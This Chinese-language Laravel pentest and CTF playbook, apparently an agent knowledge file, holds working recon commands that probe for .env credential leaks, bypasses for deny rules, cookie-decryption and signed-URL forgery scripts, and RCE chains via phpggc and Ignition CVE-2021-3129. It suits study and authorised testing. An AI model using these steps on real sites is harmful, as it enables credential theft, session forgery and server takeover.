---
title: Laravel 渗透与 CTF 利用
categories: ["web"]
topics: ["APP_KEY 与反序列化", "Ignition debug", "env 泄露", "签名 URL", "队列与命令执行面"]
signals: ["laravel_session", "XSRF-TOKEN", "_ignition", "APP_KEY", "storage/logs", "artisan"]
load_when: 目标出现 laravel_session cookie、XSRF-TOKEN、Ignition 报错页或 .env 泄露迹象，需要评估反序列化、debug 模式与签名 URL 利用面时使用。
---

# Laravel 渗透与 CTF 利用

> **适用版本**：Laravel 5.x – 11.x（5.4+ 引入 `XSRF-TOKEN` cookie 加密、5.7+ 引入签名 URL、8.x+ 引入 Ignition 2），差异在文中标注
> **最后更新**：2026-12-05
> **覆盖**：APP_KEY 与加密 cookie/反序列化、debug 模式与 Ignition、.env 泄露、路由与中间件、签名 URL、队列与命令执行面
> **参考**：Laravel 官方文档、laravel/framework 源码与变更日志、Ignition 文档、CVE 公告（CVE-2021-3129 / CVE-2018-15133）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：响应头 `Set-Cookie: laravel_session=<加密串>; path=/; httponly` 与 `XSRF-TOKEN=<urlencoded 加密串>` 成对出现；错误页出现 "Whoops! There was an error." 或 Ignition 的图形化堆栈；静态资源路径 `/build/assets/`、`/vendor/laravel/`；`/storage/logs/laravel.log` 可读。

**5 分钟命令清单**：

```bash
# 1. cookie 与响应头指纹
curl -sSI http://TARGET/ | grep -iE 'set-cookie|x-powered-by|server|x-ratelimit'

# 2. 触发错误页（同时判断 debug 是否开启）
curl -sS 'http://TARGET/index.php?x[]=1' -o /tmp/err.html -w '%{http_code}\n'
grep -oiE 'ignition|whoops|laravel|APP_KEY|vendor/laravel' /tmp/err.html | sort -u

# 3. .env 与常见泄露路径探活
for p in .env .env.example .env.bak .env.local .env.production \
         storage/logs/laravel.log composer.json composer.lock \
         _ignition/health-check _ignition/execute-solution; do
  code=$(curl -s -o /dev/null -w '%{http_code}:%{size_download}' "http://TARGET/$p")
  echo "$code  $p"
done

# 4. 路由与调试口
curl -sS -o /dev/null -w '%{http_code} /telescope\n' http://TARGET/telescope
curl -sS -o /dev/null -w '%{http_code} /_debugbar\n' http://TARGET/_debugbar
curl -sS -o /dev/null -w '%{http_code} /horizon\n' http://TARGET/horizon
curl -sS -o /dev/null -w '%{http_code} /storage/logs/laravel.log\n' http://TARGET/storage/logs/laravel.log

# 5. 签名 URL 结构观察（找任何带 signature= 的链接）
curl -sS http://TARGET/ | grep -oE 'https?://[^"'"'"' ]+signature=[a-f0-9]+' | head -5
```

| 现象 | 推断 |
| --- | --- |
| `laravel_session` + `XSRF-TOKEN` 成对出现 | 标准 Laravel，`XSRF-TOKEN` 的值是 `Crypt::encrypt` 后的 CSRF token，可拿来验证 APP_KEY |
| `_ignition/health-check` 返回 200 且 `{"can_execute_commands":true}` | Ignition 2.x 未关 debug，直接打已知的 RCE 链 |
| `_ignition/health-check` 返回 404 但错误页是 Whoops | Ignition 1.x（Laravel 5.5–6.x），需另找 gadget 链 |
| `.env` 返回 200 且含 `APP_KEY=base64:...` | 极高价值：可解 cookie、伪造 session、反序列化 RCE |
| `storage/logs/laravel.log` 可读 | 历史报错含绝对路径、SQL、甚至被写入的 payload |
| `/telescope` 或 `/_debugbar` 可访问 | 调试面板泄露请求、SQL、异常与配置 |
| 错误页显示完整路径 `/var/www/html/vendor/...` | debug=true，且绝对路径可辅助 LFI/日志写入 |
| 响应含 `X-RateLimit-Limit` | 用了 throttle 中间件，爆破需降速 |

## 核心知识点

### APP_KEY 与加密 cookie

Laravel 的 `encrypt()` 用 AES-256-CBC（默认 `cipher=AES-256-CBC`，10.x 起支持 `AES-256-GCM`），密钥即 `APP_KEY` 的 base64 解码值（32 字节），IV 随机并前置在密文里，整体再 base64 + JSON 序列化。`laravel_session` cookie 的值就是「加密后的 session id」，`XSRF-TOKEN` 是「加密后的 CSRF token」。因此：

- 拿到 `APP_KEY` → 可解开任意 cookie → 可伪造 session → 可构造任意 `serialized` 的 payload 触发反序列化。
- 未拿到 `APP_KEY` → 可用已知明文/密文对做「已知明文攻击」验证 key 是否泄露（Laravel 的 `Crypt::encrypt` 带 HMAC，CBC 下老版本的 MAC 校验可被绕过，5.6.7 之前存在 CVE-2018-15133 的 RCE 链）。

```php
// 解密当前框架加密串（在拿到 APP_KEY 后）
$key = base64_decode('base64:xxxxx=');
$payload = json_decode(base64_decode(urldecode($cookie)), true);
$iv = base64_decode($payload['iv']);
$plain = openssl_decrypt($payload['value'], 'AES-256-CBC', $key, 0, $iv);
```

### debug 模式与 Ignition

`APP_DEBUG=true` 时，异常页走 `facade/ignition`（Laravel 6/7/8 早期）或 `spatie/laravel-ignition`（8 后期/9/10+）。Ignition 2.x 暴露 `_ignition/execute-solution` 端点，可指定 `solution` 类与参数；配合 `makeViewVariableOptionalSolution` 可把任意文件内容写入日志或触发 `file_put_contents`，进而用 `php://filter` 链做 RCE（CVE-2021-3129 家族）。判定方法是先 GET `/_ignition/health-check`：

```bash
curl -sS http://TARGET/_ignition/health-check
# {"can_execute_commands":true}  → 可执行 solution，直接打 CVE-2021-3129 链
# 404                            → Ignition 未装或被路由屏蔽
```

若 `APP_DEBUG=false`，异常页只返回 500 与 `Server Error`，此时不要浪费时间在报错页上，转 `.env` 泄露与签名 URL 方向。

### .env 泄露

`.env` 是 Laravel 项目里信息密度最高的文件：`APP_KEY`、`APP_DEBUG`、`DB_*`（数据库地址与凭据）、`REDIS_*`、`MAIL_*`、`AWS_*`、`QUEUE_CONNECTION`。泄露来源：Web 根指到了项目根而非 `public/`（最常见的部署错误）、Nginx 缺少 `location ~ /\.(?!well-known).* { deny all; }`、以及 IDE 残留（`.env.swp`、`.env~`、`.env.bak`、`.env.save`）与备份压缩包（`www.zip`、`backup.tar.gz`、`storage/backup/`）。

拿到 `APP_KEY` 后的三条链路：① 伪造 session 登录后台；② 构造恶意序列化 payload 触发 `unserialize`（需要目标存在反序列化点，如 `Illuminate\Broadcasting\PendingBroadcast` 等 gadget）；③ 结合 `APP_DEBUG` 打开后的 Ignition 打 RCE。拿到 `DB_*` 后的链路：直接连数据库读 `users`/`password_resets` 表，或用 `INTO OUTFILE`/`LOAD_FILE` 落地与读文件。

### 路由与中间件

Laravel 的路由定义在 `routes/web.php`（带 `web` 中间件组：session、CSRF、cookie 加密）与 `routes/api.php`（`api` 组，默认无 session）。CTF 常见考点：

- `Route::get('/x/{id}')` 未做 `where` 约束 → 注入或类型混淆；
- `Route::any` / `Route::match` 允许意外方法；
- 中间件里的 `auth` 被 `except` 掉，导致接口无鉴权；
- `Route::resource` 暴露 `destroy`/`update` 却被前端隐藏。

枚举路由的可靠方式是看 `php artisan route:list` 的泄露（`/storage/logs` 里有时会有），或从 `debugbar` 的 Route 面板直接读。没有调试面板时，从 JS 里的 `axios.get('/api/...')` 收集路径。

### 签名 URL

`URL::temporarySignedRoute` 生成的 URL 形如 `https://host/path?expires=<unix>&signature=<64 hex>`，校验逻辑在 `Illuminate\Routing\Middleware\ValidateSignature`：`hash_hmac('sha256', $url_without_signature, $key)`，其中 `$key` 是 `APP_KEY`。这意味着：

- 拿到 `APP_KEY` → 可为任意路径与 `expires` 生成合法签名，绕过「只能通过邮件链接访问」的鉴权。
- 签名计算包含完整 URL（含 host 与 query 顺序），改任意一个字符都会失效；
- 部分实现把 `signature` 之外的参数排序后拼接，注意 `expires` 必须存在。

```php
// 生成签名 URL（本地，需 APP_KEY）
$key = base64_decode('base64:xxxxx=');
$expires = time() + 86400;
$url = "http://TARGET/download?expires={$expires}&user=1";
$sig = hash_hmac('sha256', $url, $key);
echo $url . '&signature=' . $sig;
```

### 队列与命令执行面

`QUEUE_CONNECTION` 常见 `database`/`redis`/`sync`。队列的 `payload` 是序列化后的 job 对象，反序列化发生在 worker 侧——若能写 `jobs` 表或 Redis 的 `queues:default` 列表，即可投递任意 job 触发 gadget 链。CTF 里的落点：① SQL 注入写 `jobs` 表；② Redis 未授权写队列；③ `dispatch()` 接口直接接收用户输入作为 job 参数。此外 `artisan` 相关面包括 `/horizon` 面板（队列监控，常无鉴权）、`Schedule::command()` 在 `app/Console/Kernel.php` 里拼了用户输入导致命令注入。

## 攻击链与解题流程

### Step 1 确认框架与 debug 状态
**目的**：区分「能打 Ignition」与「只能打配置泄露」两条主线。
**命令**：`curl -sSI http://TARGET/ | grep -i set-cookie`；`curl -sS 'http://TARGET/index.php?x[]=1' | grep -oiE 'ignition|whoops|APP_KEY'`；`curl -sS http://TARGET/_ignition/health-check`。
**前提**：Web 根可访问，PHP 未把异常全捕获成自定义页。
**失败分支**：自定义 500 页 → 换多种触发方式（非法路由参数、超长参数、`?id=abc` 对 int 路由、缺少必填字段的 POST）绕过自定义异常处理；仍无堆栈则放弃报错页，转 Step 2。

### Step 2 找配置泄露
**目的**：拿到 `APP_KEY`、数据库凭据或日志，这是 Laravel 里收益最高的一步。
**命令**：`for p in .env .env.bak .env.example storage/logs/laravel.log; do curl -s -o /dev/null -w "%{http_code}:%{size_download} $p\n" "http://TARGET/$p"; done`；再试 `/.git/config`、`/composer.lock`、`/www.zip`、`/storage/framework/sessions/`。
**前提**：部署错误或备份残留。
**失败分支**：全部 403/404 → 用 `curl -sS http://TARGET/.env%00` 或 `/.env../` 试探路径解析差异；仍无则走 Step 3 的应用层漏洞。

### Step 3 利用 APP_KEY（若已获取）
**目的**：把密钥变成会话伪造或代码执行。
**命令**：先用 `php -r` 或模板脚本解密 `laravel_session` 验证 key 正确，然后用 `phpggc` 生成 `Laravel/RCE` 链的 payload，用同一个 `Crypt::encrypt` 加密后替换 `XSRF-TOKEN`/`laravel_session` cookie 发请求。
**前提**：已拿到 `APP_KEY`；目标存在反序列化落点（`unserialize` 在 `Encrypter` 解密后、或业务代码里）。
**失败分支**：解密报 `MAC is invalid` → 说明 key 不对或 `cipher` 不匹配（试 `AES-128-CBC`）；解密成功但 payload 无效 → 检查 gadget 链与 PHP 版本匹配（PHP 7.4/8.x 的魔术方法行为差异）。

### Step 4 利用 Ignition（若 debug 开启）
**目的**：在没有 APP_KEY 的情况下直接 RCE。
**命令**：`curl -sS http://TARGET/_ignition/health-check` 确认；随后按 CVE-2021-3129 的链：先用 `file_put_contents` 把 `php://filter/convert.base64-decode/resource=/path/to/laravel.log` 处理成合法 PHP，再让它 include。实际打点用现成 exp（如 `laravel_ignition_exploit`）。
**前提**：`APP_DEBUG=true` 且 `facade/ignition` < 2.5.2（或 `spatie/laravel-ignition` 对应未修复版本）。
**失败分支**：`health-check` 404 → 端点被 `_ignition` 路由组屏蔽，试 `index.php/_ignition/health-check`；返回 `can_execute_commands:false` → 该 solution 不可用，改 `makeViewVariableOptionalSolution` 走日志写入链。

### Step 5 签名 URL 与业务越权
**目的**：在拿到 APP_KEY 但无 RCE 落点时，仍能越权拿 flag。
**命令**：用 Step 3 的 `hash_hmac` 模板为管理员专属路径（如 `/admin/export?user=1`、`/invoice/1/download`）生成签名 URL，带上原 `laravel_session` 发请求。
**前提**：目标使用了 `signed` 中间件；`APP_KEY` 正确。
**失败分支**：签名通过但业务仍校验会话角色 → 结合 session 伪造（`laravel_session` 里改 `_auth_<hash>` 或 `login_web_<hash>` 的值，注意 session 文件在服务端，需 `SESSION_DRIVER=file` 且可写才能直接改）；若 session 存 Redis 且不可达，转 Step 2 找数据库直接改用户。

## 常见变体与绕过

- **`XSRF-TOKEN` 不是 session id**：它只用于 CSRF 校验，伪造它不会登录；真正决定身份的是 `laravel_session` 指向的服务端 session 内容。很多人混淆这两者，导致「改了 cookie 没效果」。
- **session 服务端存储**：`SESSION_DRIVER=file` 时 session 文件在 `storage/framework/sessions/`，若能写文件（如日志写入）可直接写 session；`redis`/`database` 驱动则要能碰对应后端。
- **`APP_KEY` 格式**：必须是 `base64:` 前缀 + 32 字节 base64；直接拿字符串当 key 会解密失败。
- **CBC 与 GCM 差异**：Laravel 10+ 默认 `AES-256-GCM`，`phpggc` 生成的 payload 加密方式需匹配；GCM 有 AEAD 校验，不能像 CBC 那样做 padding oracle。
- **反序列化落点**：`Encrypter::decrypt` 的 `$unserialize=true` 是默认值，但很多业务代码用 `decrypt($v, false)`，此时只能篡改明文不能 RCE。
- **Ignition 端点前缀**：部分项目用 `_ignition` 之外的 `config('ignition.register_routes')` 自定义，或放在 `index.php` 之后；先 `curl -sSI http://TARGET/_ignition/health-check` 看 `Allow` 头。
- **`.env` 被 Nginx 拒绝**：`location ~ /\.` 规则会 403，但 `/.env%20`、`/.env.`、`/..%2f.env`、`/.env%00` 可能绕过不同服务器的规范化差异；也试大小写 `/.ENV`（Linux 下区分）。
- **Horizon/Telescope 鉴权**：默认在 `non-local` 环境下需要 `Gate::define`，但大量项目直接 `Horizon::auth(fn() => true)`，先探活再判断。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/备注 |
| --- | --- | --- |
| phpggc | 生成 Laravel gadget 链 | `phpggc Laravel/RCE9 system id` 等，需匹配目标版本 |
| laravel_ignition_exploit | CVE-2021-3129 利用 | Python3，需目标 `_ignition` 开放 |
| laravel-crypto-killer | 解密/伪造 cookie（已知明文攻击） | 适合有明文密文对时反推 key |
| curl + jq | 手工探测 | 处理 JSON 响应 |
| nuclei | 批量模板 | `-tags laravel,exposure` |
| php-cli + openssl | 本地加解密验证 | 确认 key 与 cipher |

### 模板 1：解密与重加密 cookie

```php
<?php
// laravel_cookie.php <base64:APP_KEY> <cookie_value>
$keyRaw = $argv[1]; $cookie = urldecode($argv[2]);
$key = base64_decode(str_replace('base64:', '', $keyRaw));
$p = json_decode(base64_decode($cookie), true);
foreach (['AES-256-CBC', 'AES-128-CBC'] as $cipher) {
    $ivLen = openssl_cipher_iv_length($cipher);
    $iv  = base64_decode($p['iv']);
    $tag = isset($p['tag']) ? base64_decode($p['tag']) : null;
    $pt  = openssl_decrypt($p['value'], $cipher, $key, 0, $iv, $tag ?? '');
    if ($pt !== false) { echo "[$cipher] $pt\n"; break; }
}
```

### 模板 2：生成签名 URL

```bash
# sign.sh <APP_KEY_base64> <base_url_without_signature> [ttl_seconds]
KEY=$(echo "$1" | sed 's/^base64://' | base64 -d | xxd -p -c 256)
TTL=${3:-86400}
URI="$2"
EXP=$(( $(date +%s) + TTL ))
URL="${URI}$( [[ "$URI" == *\?* ]] && echo '&' || echo '?' )expires=${EXP}"
SIG=$(printf '%s' "$URL" | openssl dgst -sha256 -mac HMAC -macopt hexkey:$KEY | awk '{print $2}')
echo "${URL}&signature=${SIG}"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `XSRF-TOKEN` 当登录态 | 伪造后仍是未登录 | 只改 `laravel_session`，并确认服务端 session 存储可写 |
| APP_KEY 少了 `base64:` 前缀处理 | `openssl_decrypt` 返回 false | 先 `str_replace('base64:','',$k)` 再 base64_decode |
| cipher 猜错 | 解密失败但 key 正确 | 依次试 AES-256-CBC / AES-128-CBC / AES-256-GCM（带 tag） |
| Ignition 直接打 execute-solution | 返回 404 或 500 | 先 `_ignition/health-check` 确认 `can_execute_commands` |
| 反序列化 payload 版本不匹配 | 解密成功但 500 且无回显 | 用 phpggc 的 `-f` 指定框架版本，或换 gadget 链 |
| 签名 URL 改了 query 顺序 | `invalid signature` | 签名必须覆盖最终完整 URL，参数顺序不能变 |
| `.env` 403 就放弃 | 漏掉真实泄露 | 换路径变形、试 `/.env.bak`、`/public/.env`、检查备份包 |
| 日志文件路径猜错 | `storage/logs/laravel.log` 404 | 从错误页的绝对路径反推，或试 `storage/logs/laravel-2026-12-05.log` |

## 进阶方向

- **gadget 链构造**：`Illuminate\Broadcasting\PendingBroadcast` + `Faker\Generator`、`Illuminate\Validation\Validator` 等经典链，按 PHP 版本与 Laravel 版本选型；自研链可从 `__destruct`/`__wakeup` 的可控属性出发。
- **Padding oracle**：Laravel 5.6.7 之前 CBC 模式下 MAC 与密文分离校验不严，配合 `_ignition` 或日志写入可做 padding oracle 恢复明文/伪造密文。
- **队列注入**：`QUEUE_CONNECTION=database` 时 `jobs` 表的 `payload` 字段即反序列化入口；Redis 驱动下 `queues:default` 列表同理。
- **Blade 模板注入**：用户可控的 Blade 字符串经 `Blade::render` 或 `view()->make($userInput)` 可导致 `{{ }}` 求值 → RCE。
- **`APP_DEBUG` + `phpinfo`**：部分项目在 debug 下暴露 `.env` 变量表，配合 `_ignition` 的 `SolutionProviderRepository` 可枚举可用 solution 类。
- **Laravel Octane / RoadRunner**：常驻内存模型下，`$_SERVER` 与静态变量污染可跨请求，注意 `APP_KEY` 与 session 的隔离问题。

## 参考来源

1. Laravel Docs: Encryption — https://laravel.com/docs/11.x/encryption（访问于 2026-12-05）
2. Laravel Docs: Signed URLs — https://laravel.com/docs/11.x/urls#signed-urls（访问于 2026-12-05）
3. Laravel Docs: Configuration (.env) — https://laravel.com/docs/11.x/configuration（访问于 2026-12-05）
4. Ignition (facade) 仓库 — https://github.com/facade/ignition（访问于 2026-12-05）
5. spatie/laravel-ignition — https://github.com/spatie/laravel-ignition（访问于 2026-12-05）
6. CVE-2021-3129 公告（Ignition RCE） — https://nvd.nist.gov/vuln/detail/CVE-2021-3129（访问于 2026-12-05）
7. CVE-2018-15133 公告（Laravel 反序列化） — https://nvd.nist.gov/vuln/detail/CVE-2018-15133（访问于 2026-12-05）
8. phpggc (PHP Generic Gadget Chains) — https://github.com/ambionics/phpggc（访问于 2026-12-05）
9. Laravel Docs: Queues — https://laravel.com/docs/11.x/queues（访问于 2026-12-05）
